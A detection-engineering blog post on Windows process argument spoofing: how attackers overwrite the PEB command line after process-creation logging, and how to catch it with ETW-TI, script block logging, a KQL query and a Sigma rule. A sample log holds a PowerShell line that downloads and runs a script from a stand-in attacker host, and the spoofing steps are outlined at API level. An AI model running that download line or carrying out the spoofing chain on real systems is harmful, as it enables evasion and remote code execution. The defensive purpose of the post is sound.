---
title: "Detecting Process Argument Spoofing: Telemetry Gaps, PEB Inspection, and Detection Engineering"
description: "An in-depth look at how adversaries alter command-line arguments in memory to evade process creation logging, and how defenders can bridge the telemetry gap."
date: "2026-11-29"
tags: ["Detection Engineering", "Windows Internals", "Threat Hunting", "Telemetry"]
category: "Cyber Security"
difficulty: "Advanced"
author: "Abdul Muqeet Tabraiz"
image: "/images/blog/2026-11-29-detecting-process-argument-spoofing-telemetry-gaps-peb-inspection-and-detection-.svg"
---

Process creation telemetry is one of the foundational data sources in modern Security Operations Centers (SOCs). Security Information and Event Management (SIEM) rules, Endpoint Detection and Response (EDR) behavioral engines, and threat hunting queries heavily rely on process command-line strings captured during execution. Whether parsing Windows Event ID 4688 or Sysmon Event ID 1, security analysts rely on command-line arguments to spot encoded PowerShell commands, suspicious flag combinations, or obfuscated script executions.

However, adversaries have long exploited a fundamental design boundary in Windows process initialization: the command line stored in user-mode memory is mutable. Process Argument Spoofing allows an attacker to execute arbitrary commands while presenting a benign command-line string to standard process creation logging routines.

Understanding how this technique evades static process telemetry requires examining Windows kernel callbacks, user-mode structures, and detection engineering strategies capable of identifying command-line manipulation.

---

## Technical Anatomy of Argument Spoofing

To understand why traditional logging misses spoofed process arguments, we must look at how Windows initializes a user-mode process and where process logging routines extract telemetry.

### Windows Process Initialization Sequence

When a process is spawned via the `CreateProcessW` API, the operating system executes several distinct steps:

1. **Kernel Object Creation**: Executive process (`EPROCESS`) and executive thread (`ETHREAD`) structures are allocated in kernel space.
2. **Address Space Initialization**: The virtual address space is allocated, and image sections (`NTDLL.dll`, main executable) are mapped into memory.
3. **Process Environment Block (PEB) Setup**: User-mode structures are populated. This includes the `PEB` and its child structure `RTL_USER_PROCESS_PARAMETERS`.
4. **Kernel Notification Callbacks**: The kernel invokes registered `PspCreateProcessNotifyRoutine` callbacks. EDR drivers and auditing subsystems process this notification to log process creation events.
5. **Thread Execution**: The initial thread is created and scheduled for execution.

### Overwriting `RTL_USER_PROCESS_PARAMETERS`

The command line used by a process is stored inside the `PEB` within the `RTL_USER_PROCESS_PARAMETERS` structure:

```c
typedef struct _RTL_USER_PROCESS_PARAMETERS {
    ULONG MaximumLength;
    ULONG Length;
    ULONG Flags;
    ULONG DebugFlags;
    HANDLE ConsoleHandle;
    ULONG ConsoleFlags;
    HANDLE StandardInput;
    HANDLE StandardOutput;
    HANDLE StandardError;
    CURDIR CurrentDirectory;
    UNICODE_STRING DllPath;
    UNICODE_STRING ImagePathName;
    UNICODE_STRING CommandLine; // <-- Target for spoofing
} RTL_USER_PROCESS_PARAMETERS, *PRTL_USER_PROCESS_PARAMETERS;
```

The `CommandLine` field is a standard `UNICODE_STRING` containing a length, maximum length, and a pointer (`Buffer`) to the wide-character string in the target process address space.

In a standard execution scenario, an adversary performs the following attack chain:

1. **Create Suspended Process**: Call `CreateProcessW` with the `CREATE_SUSPENDED` flag, passing a benign command line (e.g., `powershell.exe -NoProfile -Help`).
2. **Locate PEB**: Use `NtQueryInformationProcess` with the `ProcessBasicInformation` class to obtain the remote process's `PEB` base address.
3. **Locate Process Parameters**: Read the `PEB->ProcessParameters` pointer from the remote address space using `ReadProcessMemory`.
4. **Patch Buffer**: Overwrite the `CommandLine.Buffer` with the actual malicious payload (e.g., `powershell.exe -enc SQBFAFgA...`) using `WriteProcessMemory`. Optionally, the `Length` field is updated.
5. **Resume Process**: Call `ResumeThread`.

When `powershell.exe` initializes its host environment, it reads its command-line parameters directly from its own `PEB`. It executes the overwritten malicious string rather than the original command line passed during `CreateProcessW`.

```
[ Attacker Process ]
       │
       ├── 1. CreateProcessW("powershell.exe -Help", CREATE_SUSPENDED)
       │      │
       │      └──> [ Kernel Callback: PspCreateProcessNotifyRoutine ]
       │           └──> Logs: "powershell.exe -Help" (Event 4688 / Sysmon 1)
       │
       ├── 2. WriteProcessMemory(PEB->ProcessParameters->CommandLine, "-enc SQBFA...")
       │
       └── 3. ResumeThread()
              │
              └──> Target Process Executes: "-enc SQBFA..."
```

---

## The Telemetry Gap

Why do traditional event logs capture the benign string instead of the malicious one?

The core issue comes down to **telemetry capture timing**.

### Kernel Callbacks vs. User-Mode Memory

When Windows auditing (Event ID 4688) or Sysmon (Event ID 1) constructs a process creation event, it relies on kernel callbacks (`PspCreateProcessNotifyRoutine`). This routine triggers during Step 4 of the process creation sequence—*before* the process thread starts, but *after* the initial `PEB` structures are populated by the parent process.

At the exact moment the kernel callback fires:
* The original argument string (`powershell.exe -Help`) resides in the memory buffer.
* The logging component captures this buffer and commits it to the event log.
* The process is then held in a suspended state.

The attacker's user-mode code regains control *after* the kernel callback has already completed. When `WriteProcessMemory` modifies the buffer in step 4 of the attack chain, no second process-creation callback is triggered because no new process is being created. The audit system has already recorded its event.

### What Telemetry Captures

| Event Source | Telemetry Captured | Vulnerable to Spoofing? | Reason |
| :--- | :--- | :--- | :--- |
| **Windows Event ID 4688** | Command Line at Creation | **Yes** | Reads buffer during initial creation callback. |
| **Sysmon Event ID 1** | Command Line at Creation | **Yes** | Relies on kernel process notification callback. |
| **ETW (`Microsoft-Windows-Kernel-Process`)** | Image & Initial Parameters | **Yes** | Triggered during kernel process initialization. |
| **PowerShell Script Block Logging (ID 4104)** | Executed Script Blocks | **No** | Captures code at engine execution time inside `System.Management.Automation`. |
| **AMSI (Antimalware Scan Interface)** | Un-obfuscated Buffer | **No** | Evaluates payload in memory prior to engine execution. |

---

## Detection Strategies & Telemetry Sources

Because standard process creation logs are insufficient on their own to detect argument spoofing, detection engineers must layer additional telemetry sources and look for post-execution artifacts.

### 1. Dual-Reading / Memory Inspection Telemetry

Advanced EDR agents hook `NtQueryInformationProcess` or monitor remote memory operations (`NtWriteVirtualMemory`). If an endpoint sensor inspects the process memory space at process creation *and* periodically re-inspects the `PEB` when memory modification handles are requested, it can compare the two values.

If the command line captured via `PspCreateProcessNotifyRoutine` differs from the string returned by reading `PEB->ProcessParameters->CommandLine` at thread startup, argument spoofing has occurred.

### 2. Behavioral Correlation & Child Process Discrepancies

Adversaries often execute complex binaries via argument spoofing. For instance, an attacker might spawn `cmd.exe` with benign parameters (`cmd.exe /c echo hello`) but overwrite the argument to launch a netsh helper or network connection:

```
Spoofed Parent Command Line:  cmd.exe /c echo hello
Actual Execution Behavior:   Spawns ping.exe 10.0.0.5 or initiates outbound TCP/443 connection.
```

When writing detection rules, look for mismatches between the declared parent command line and child process execution or network activity.

#### Example KQL Query (Sentinel / Defender for Endpoint)

```kql
// Detect suspicious network activity or child process creation from processes 
// whose logged command line suggests benign or unrelated activity.
DeviceProcessEvents
| where Timestamp > ago(24h)
| where ProcessCommandLine has_any ("-Help", "/?", "echo", "ping 127.0.0.1")
| join kind=inner (
    DeviceNetworkEvents
    | where Timestamp > ago(24h)
    | where RemoteIPType == "Public"
) on $left.DeviceAddress == $right.DeviceAddress and $left.ProcessId == $right.ProcessId
| project Timestamp, DeviceName, FileName, ProcessCommandLine, RemoteIP, RemoteUrl
```

### 3. Application-Layer Telemetry (PowerShell, WMI, Scripting Engines)

If an adversary spoofs arguments to `powershell.exe` (e.g., passing `powershell.exe -version` to creation logs, then overwriting with a malicious payload), lower-level logging engines capture the true payload.

* **PowerShell Event ID 4104 (Script Block Logging)**: Captures the actual code blocks executed by the engine, regardless of what process creation logged.
* **AMSI Events (Event ID 1118 / Provider `Microsoft-Antimalware-Scan-Interface`)**: Logs the content sent to AMSI for evaluation.

If Process Creation logs show `powershell.exe -version`, but Event ID 4104 logs an encoded script block or network download string from the same `ProcessId` within the same second, you have high-confidence evidence of command-line spoofing.

```
Log Source 1: Sysmon Event ID 1
ProcessId: 4812
Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
CommandLine: powershell.exe -Help

Log Source 2: PowerShell Event ID 4104
ProcessId: 4812
ScriptBlockText: IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/stage2.ps1')
```

### 4. Memory Telemetry via ETW-TI (Threat Intelligence)

The `Microsoft-Windows-Threat-Intelligence` ETW provider generates events when processes call APIs like `NtWriteVirtualMemory` or `SetThreadContext` against remote processes. 

Specifically, detecting cross-process memory writes into the address space of newly spawned suspended processes provides direct visibility into argument manipulation or process injection:

* **Event**: `KERNEL_THREATINT_VIRTUAL_WRITE`
* **Target Process**: Suspended process (e.g., `cmd.exe`, `powershell.exe`).
* **Source Process**: Non-system executable (e.g., suspicious binary in `C:\Users\Public\`).

---

## Practical Engineering Example: Detecting Inconsistencies

Let's look at how a detection rule can be structured when correlated logs are available in a SIEM.

### Sigma Rule Concept: PowerShell Command-Line Mismatch

The following Sigma rule detects cases where process creation telemetry records a benign or minimal PowerShell command line, but script block logging captures suspicious execution from the same process instance.

```yaml
title: PowerShell Command Line Mismatch (Possible Argument Spoofing)
id: c4e3b12a-8921-4f93-8b7a-9a997d8123ef
status: experimental
description: Detects discrepancies between logged process creation command lines and executed PowerShell script blocks.
author: Abdul Muqeet Tabraiz
date: 2026-11-29
logsource:
  category: process_creation
  product: windows
detection:
  selection_proc:
    Image|endswith: '\powershell.exe'
    CommandLine|contains:
      - '-Help'
      - '/?'
      - 'powershell.exe -NoExit'
  filter_legit:
    CommandLine|contains: 'Get-Help'
  condition: selection_proc and not filter_legit
falsepositives:
  - Administrative troubleshooting scripts using generic flags.
level: high
```

Pairing this with a second-stage correlation rule checking for PowerShell ScriptBlock Event ID 4104 within the same `ProcessId` yields high-fidelity alerts.

---

## Operational Trade-Offs and Limitations

Detecting process argument spoofing brings operational engineering challenges that defenders must navigate:

1. **Memory Inspection Overhead**: Real-time monitoring of all `WriteProcessMemory` calls or continuous PEB polling introduces measurable CPU and memory overhead. Most EDRs implement heuristics to target only suspended process creations or specific high-risk binaries (`cmd.exe`, `powershell.exe`, `wmic.exe`, `mshta.exe`).
2. **False Positives in Legacy Software**: Certain legitimate software suites, installers, and legacy application wrappers perform internal command-line patching or initialize subprocesses using custom routine wrappers that modify PEB parameters post-creation.
3. **Telemetry Volume**: Enabling deep ETW Threat Intelligence providers or full Script Block logging generates large data volumes. Proper ingestion filtering at the agent level is mandatory to prevent log pipeline exhaustion.

---

## Defensive Recommendations

To address the threat of process argument spoofing, implement a multi-layered defense strategy:

* **Upgrade Endpoint Detection Agents**: Ensure your EDR vendor utilizes kernel-level memory inspection and monitors `NtWriteVirtualMemory` operations targeted at suspended processes.
* **Enable Script Block Logging and AMSI**: Relying solely on process creation logs (Event ID 4688 / Sysmon 1) leaves a known telemetry gap. Enforce PowerShell Event ID 4104 and AMSI telemetry across endpoints.
* **Monitor Suspended Process Creation**: Build behavioral alerts for unprivileged processes creating child processes in a suspended state (`CREATE_SUSPENDED` flag `0x00000004`), particularly when followed quickly by remote process handle opens with `PROCESS_VM_WRITE` and `PROCESS_VM_OPERATION` access rights.
* **Correlate Behavioral Indicators**: Treat process command lines as *indicative* rather than absolute truth. Rely on child process lineage, network connections, file write operations, and script block contents to drive primary detection logic.

---

## Conclusion

Process Argument Spoofing highlights the limitation of relying on a single telemetry source. While process creation logs remain vital for threat detection, adversaries can manipulate user-mode memory structures like the PEB before execution begins.

By understanding the timing of kernel callbacks, monitoring user-mode memory operations, and correlating process telemetry with application-layer events like AMSI and Script Block logging, detection engineers can effectively close the blindspot and identify command-line spoofing in operational environments.
